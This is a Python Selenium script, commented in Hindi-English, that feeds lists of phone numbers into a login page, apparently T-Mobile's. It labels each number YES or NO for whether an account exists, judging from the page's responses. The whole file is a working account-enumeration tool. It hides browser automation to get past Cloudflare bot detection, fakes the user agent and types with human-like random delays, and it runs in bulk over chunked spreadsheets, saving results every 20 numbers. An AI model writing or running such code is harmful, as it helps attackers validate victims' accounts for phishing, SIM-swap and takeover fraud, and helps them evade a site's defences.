import os
import pandas as pd
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.keys import Keys
import time
import random

WEBSITE_URL = os.environ.get('WEBSITE_URL')
CHUNK_ID = os.environ.get('CHUNK_ID', '0')

def handle_cookies(driver):
    """Cookies popup ko handle karein"""
    time.sleep(2)
    cookie_selectors = [
        "//button[contains(translate(normalize-space(.), 'ACCEPT', 'accept'), 'accept')]",
        "//button[contains(translate(normalize-space(.), 'ALLOW', 'allow'), 'allow')]",
        "//button[contains(translate(normalize-space(.), 'AGREE', 'agree'), 'agree')]",
        "//button[contains(translate(normalize-space(.), 'ALLOW ALL', 'allow all'), 'allow all')]",
        "//button[contains(translate(normalize-space(.), 'ACCEPT ALL', 'accept all'), 'accept all')]",
        "//button[contains(translate(normalize-space(.), 'GOT IT', 'got it'), 'got it')]",
        "//button[contains(translate(normalize-space(.), 'OK', 'ok'), 'ok')]",
        "//button[contains(text(), 'Allow')]",
        "//button[contains(text(), 'Accept')]"
    ]
    for selector in cookie_selectors:
        try:
            cookie_btn = WebDriverWait(driver, 2).until(
                EC.element_to_be_clickable((By.XPATH, selector))
            )
            driver.execute_script("arguments[0].scrollIntoView(true);", cookie_btn)
            time.sleep(0.5)
            driver.execute_script("arguments[0].click();", cookie_btn)
            print(f"Cookie accepted")
            time.sleep(2)
            return True
        except:
            continue
    return False

def process_number(driver, number, idx):
    try:
        print(f"\n--- Processing {number} ---")
        driver.get(WEBSITE_URL)
        
        # Cloudflare/initial load ke liye wait
        time.sleep(random.uniform(4, 7))
        
        # Cookies handle karein
        handle_cookies(driver)
        
        # Input field dhoondhein (T-Mobile specific + general)
        input_selectors = [
            '#username', '#email', '#phone', '#loginID',
            'input[name="username"]', 'input[name="email"]', 'input[name="phone"]',
            'input[placeholder*="Username" i]', 'input[placeholder*="Account" i]',
            'input[placeholder*="Phone" i]', 'input[placeholder*="Email" i]',
            'input[type="text"]', 'input[type="email"]', 'input[type="tel"]'
        ]
        
        input_elem = None
        for selector in input_selectors:
            try:
                input_elem = WebDriverWait(driver, 5).until(
                    EC.element_to_be_clickable((By.CSS_SELECTOR, selector))
                )
                if input_elem.is_displayed():
                    print(f"Found input field: {selector}")
                    break
            except:
                continue
        
        if not input_elem:
            driver.save_screenshot(f'error_no_input_{CHUNK_ID}_{idx}.png')
            print("ERROR: Input field not found")
            return "ERROR"
        
        # Human ki tarah type karein (ek ek character)
        driver.execute_script("arguments[0].scrollIntoView(true);", input_elem)
        time.sleep(1)
        input_elem.click()
        time.sleep(0.5)
        input_elem.clear()
        time.sleep(0.5)
        
        for char in str(number):
            input_elem.send_keys(char)
            time.sleep(random.uniform(0.05, 0.15))
        
        time.sleep(1)
        
        # Next/Continue button dhoondhein
        next_selectors = [
            '//button[contains(text(), "Next")]',
            '//button[contains(text(), "Continue")]',
            '//button[contains(text(), "Sign In")]',
            '//button[contains(text(), "Find")]',
            '//button[contains(text(), "Search")]',
            '//input[@type="submit"]',
            'button[type="submit"]'
        ]
        
        next_btn = None
        for selector in next_selectors:
            try:
                next_btn = WebDriverWait(driver, 5).until(
                    EC.element_to_be_clickable((By.XPATH, selector))
                )
                if next_btn.is_displayed():
                    print(f"Found next button: {selector}")
                    break
            except:
                continue
        
        if not next_btn:
            driver.save_screenshot(f'error_no_next_{CHUNK_ID}_{idx}.png')
            print("ERROR: Next button not found")
            return "ERROR"
        
        driver.execute_script("arguments[0].scrollIntoView(true);", next_btn)
        time.sleep(0.5)
        driver.execute_script("arguments[0].click();", next_btn)
        
        # Response ka wait
        time.sleep(random.uniform(5, 8))
        
        # Debugging screenshot
        driver.save_screenshot(f'debug_after_next_{CHUNK_ID}_{idx}.png')
        
        # Page source check karein
        page_source = driver.page_source.lower()
        
        # ============================================
        # 🔴 NO CONDITIONS (Account Does NOT Exist)
        # ============================================
        if ("let's get you logged in" in page_source or 
            "what type of account" in page_source or
            "couldn't find your account" in page_source or
            "account not found" in page_source or
            "invalid username" in page_source or
            "we couldn't find an account" in page_source):
            print(f"Result for {number}: NO")
            return "NO"
        
        # ============================================
        # 🟢 YES CONDITIONS (Account EXISTS)
        # ============================================
        elif ("welcome" in page_source or
              "enter your password" in page_source or
              "log in with password" in page_source or
              "log in with face" in page_source or
              "verify your identity" in page_source or
              "continue with face" in page_source or
              "we'll send a code" in page_source or
              "send a code" in page_source or
              "choose how you want" in page_source or
              "log in using your phone" in page_source or
              "sim authentication" in page_source or
              "we'll use sim authentication" in page_source or
              "password" in page_source):
            print(f"Result for {number}: YES")
            return "YES"
        
        # ============================================
        # ⚠️ UNKNOWN (Kuch match nahi hua)
        # ============================================
        else:
            driver.save_screenshot(f'unknown_{CHUNK_ID}_{idx}.png')
            print(f"Result for {number}: UNKNOWN")
            return "UNKNOWN"
            
    except Exception as e:
        error_msg = str(e)
        print(f"Exception for {number}: {error_msg}")
        try:
            driver.save_screenshot(f'error_exception_{CHUNK_ID}_{idx}.png')
        except:
            pass
        return "ERROR"

def main():
    chunk_file = f'./chunks/chunk_{CHUNK_ID}.xlsx'
    df = pd.read_excel(chunk_file, dtype=str)
    
    # Stealth Chrome Options
    options = Options()
    options.add_argument('--headless=new')
    options.add_argument('--no-sandbox')
    options.add_argument('--disable-dev-shm-usage')
    options.add_argument('--disable-gpu')
    options.add_argument('--window-size=1920,1080')
    options.add_argument('--disable-blink-features=AutomationControlled')
    options.add_argument('--disable-notifications')
    options.add_argument('--disable-popup-blocking')
    options.add_argument('--user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36')
    options.add_experimental_option('excludeSwitches', ['enable-automation', 'enable-logging'])
    options.add_experimental_option('useAutomationExtension', False)
    
    driver = webdriver.Chrome(options=options)
    
    # Webdriver flag hide karein (Cloudflare bypass)
    driver.execute_cdp_cmd('Page.addScriptToEvaluateOnNewDocument', {
        'source': 'Object.defineProperty(navigator, "webdriver", {get: () => undefined});'
    })
    
    results = []
    total = len(df)
    result_file = f'result_{CHUNK_ID}.xlsx'
    
    try:
        for idx, row in df.iterrows():
            number = str(row['Number']).strip()
            print(f"Processing {idx+1}/{total}: {number}")
            result = process_number(driver, number, idx)
            results.append({'Number': number, 'Result': result})
            
            # 🔥 AUTO-SAVE: Har 20 numbers ke baad file save karega
            if (idx + 1) % 20 == 0 or (idx + 1) == total:
                temp_df = pd.DataFrame(results)
                temp_df.to_excel(result_file, index=False)
                print(f"💾 Auto-saved: {idx+1}/{total}")
                
    finally:
        driver.quit()
        # Final save
        final_df = pd.DataFrame(results)
        final_df.to_excel(result_file, index=False)
        print(f"✅ Chunk {CHUNK_ID} completed: {len(results)} numbers processed")

if __name__ == '__main__':
    main()
